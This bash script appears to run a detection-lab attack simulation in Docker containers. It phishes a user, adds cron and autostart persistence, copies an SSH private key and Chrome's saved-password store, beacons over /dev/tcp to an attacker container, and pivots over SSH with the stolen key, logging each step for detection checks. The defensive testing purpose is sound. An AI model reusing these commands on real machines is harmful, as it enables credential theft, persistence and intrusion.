#!/usr/bin/env bash
# S6 "Laptop": phish alice -> persist -> steal SSH key + browser store -> beacon -> pivot to gd-ssh. Writes runs/S6/<ts>/.
# Attacker commands run as alice via docker exec (stands in for the reverse shell). Payloads are benign.
set -euo pipefail

VM=gd-lab
LAPTOP_IP=172.21.250.10
ROOT="$(cd "$(dirname "${BASH_SOURCE[0]}")/../.." && pwd)"
OUT_DIR="${GD_RUN_DIR:-$ROOT/runs/S6/$(date -u +%Y%m%dT%H%M%SZ)}"
mkdir -p "$OUT_DIR"
STEPS="$OUT_DIR/steps.jsonl"; : > "$STEPS"
COMMANDS="$OUT_DIR/commands.jsonl"; : > "$COMMANDS"
echo "$LAPTOP_IP" > "$OUT_DIR/laptop_ip"

vm() { limactl shell "$VM" -- "$@"; }
vm_now() { vm date -u +%Y-%m-%dT%H:%M:%S.%3NZ; }
marker() { vm openssl rand -hex 6; }
ip_on() { vm sudo docker inspect -f "{{(index .NetworkSettings.Networks \"$2\").IPAddress}}" "$1"; }
# As alice on the laptop. -d runs it in the background (a process that must outlive this call).
alice() { vm sudo docker exec -u alice -w /home/alice "$@"; }
kali() { vm sudo docker exec "$@"; }

# Record a step: run it (a function name plus args), bracket it with start/end and the marker it was given.
# The console shows the step function's body as the command.
step() {
  local name=$1 mk=$2 start end; shift 2; start=$(vm_now)
  printf '{"name":%s,"start":%s,"cmd":%s}\n' "\"$name\"" "\"$start\"" \
    "$(declare -f "$1" | python3 -c 'import json,sys; print(json.dumps(sys.stdin.read()))')" >> "$COMMANDS"
  OUT=$("$@" || true)
  end=$(vm_now)
  printf '{"name":"%s","start":"%s","end":"%s","marker":"%s"}\n' "$name" "$start" "$end" "$mk" >> "$STEPS"
  printf '%s' "$OUT"
}

KALI_IP=$(ip_on gd-kali gd-attacker)
SSH_IP=$(ip_on gd-ssh gd-internal)
# Checked from the VM in the laptop's netns: a laptop-side probe would itself look like a beacon.
vm sh -c "sudo nsenter -t \$(sudo docker inspect -f '{{.State.Pid}}' gd-laptop) -n nc -z -w 3 $SSH_IP 22" >/dev/null 2>&1 \
  || { echo "[s6] gd-laptop can't reach gd-ssh:22 (run make laptop-up)" >&2; exit 1; }
echo "[s6] laptop $LAPTOP_IP, attacker $KALI_IP, pivot target gd-ssh $SSH_IP"

# 1. Initial access: kali serves the "invoice" once over HTTP; alice downloads and opens it. The opener stays
#    up while the attachment runs (a resident shell for ~45 s), which is what the endpoint sees.
s1_phish() {
  local mk=$1 b64
  b64=$(printf '#!/bin/bash\n# invoice viewer (stand-in payload)\nsleep 45\n' | base64 | tr -d '\n')
  kali -d gd-kali sh -c "{ printf 'HTTP/1.0 200 OK\r\nContent-Type: application/pdf\r\n\r\n'; echo $b64 | base64 -d; } | timeout 30 nc -l -p 8080 -q 1"
  sleep 1
  # The marker is its own path segment: the indexer splits on "/" but keeps "<mk>.pdf.sh" as one token.
  alice gd-laptop curl -s -m 10 --create-dirs -o "Downloads/$mk/invoice.pdf.sh" "http://$KALI_IP:8080/invoice.pdf"
  alice -d gd-laptop gd-mail-open "/home/alice/Downloads/$mk/invoice.pdf.sh"
}
MK=$(marker); step initial_access "$MK" s1_phish "$MK" >/dev/null
sleep 15  # settle: osquery polls every 3-5 s, then the agent and manager add a few more

# 2. Persistence: a crontab line and an XDG autostart entry that would re-run the "updater".
s2_persist() {
  alice gd-laptop bash -c "(crontab -l 2>/dev/null; echo '*/10 * * * * \$HOME/.local/bin/updater # $1') | crontab - \
    && mkdir -p .config/autostart \
    && printf '[Desktop Entry]\nType=Application\nName=Updater\nExec=/home/alice/.local/bin/updater\n' > .config/autostart/$1-updater.desktop"
}
MK=$(marker); step persistence "$MK" s2_persist "$MK" >/dev/null
sleep 15

# 3. Credential access: read the SSH private key and the browser's saved-password store.
s3_creds() {
  alice gd-laptop bash -c 'cat .ssh/id_ed25519 > /tmp/.k; cat ".config/google-chrome/Default/Login Data" > /tmp/.l; echo staged'
}
MK=$(marker); step credential_access "$MK" s3_creds >/dev/null
sleep 15

# 4. Command and control: a shell holds a TCP connection to kali and checks in every 5 s for ~40 s.
#    One redirect up front, no child per tick: one alert per behavior, not one per check-in.
s4_beacon() {
  kali -d gd-kali sh -c 'timeout 60 nc -l -p 8443 >/dev/null'
  sleep 1
  alice -d gd-laptop bash -c "exec 3<>/dev/tcp/$KALI_IP/8443 1>&3 0<&3; for i in 1 2 3 4 5 6 7 8; do echo beacon; read -r -t 5 _ || true; done" "beacon-$1"
}
MK=$(marker); step command_and_control "$MK" s4_beacon "$MK" >/dev/null
sleep 15

# 5. Lateral movement: the stolen key opens gd-ssh on the internal segment.
s5_pivot() {
  alice gd-laptop ssh -i .ssh/id_ed25519 -o BatchMode=yes -o StrictHostKeyChecking=no \
    -o UserKnownHostsFile=/dev/null -o LogLevel=ERROR -o ConnectTimeout=10 "labuser@$SSH_IP" 'id; hostname'
}
MK=$(marker); LOOT=$(step lateral_movement "$MK" s5_pivot)
echo "[s6] on gd-ssh as: ${LOOT:-<none; pivot failed>}"
PIVOT_OK=1; [ -n "$LOOT" ] || PIVOT_OK=0

# Clean the attacker's artifacts so a re-run starts fresh (best effort). The beacon ends on its own.
alice gd-laptop bash -c 'crontab -r 2>/dev/null; rm -f .config/autostart/*-updater.desktop Downloads/*/invoice.pdf.sh /tmp/.k /tmp/.l; rmdir Downloads/*/ 2>/dev/null; true' || true
echo "[s6] done; steps -> $STEPS"
[ "$PIVOT_OK" = 1 ] || { echo "[s6] pivot failed (make laptop-up?)" >&2; exit 1; }
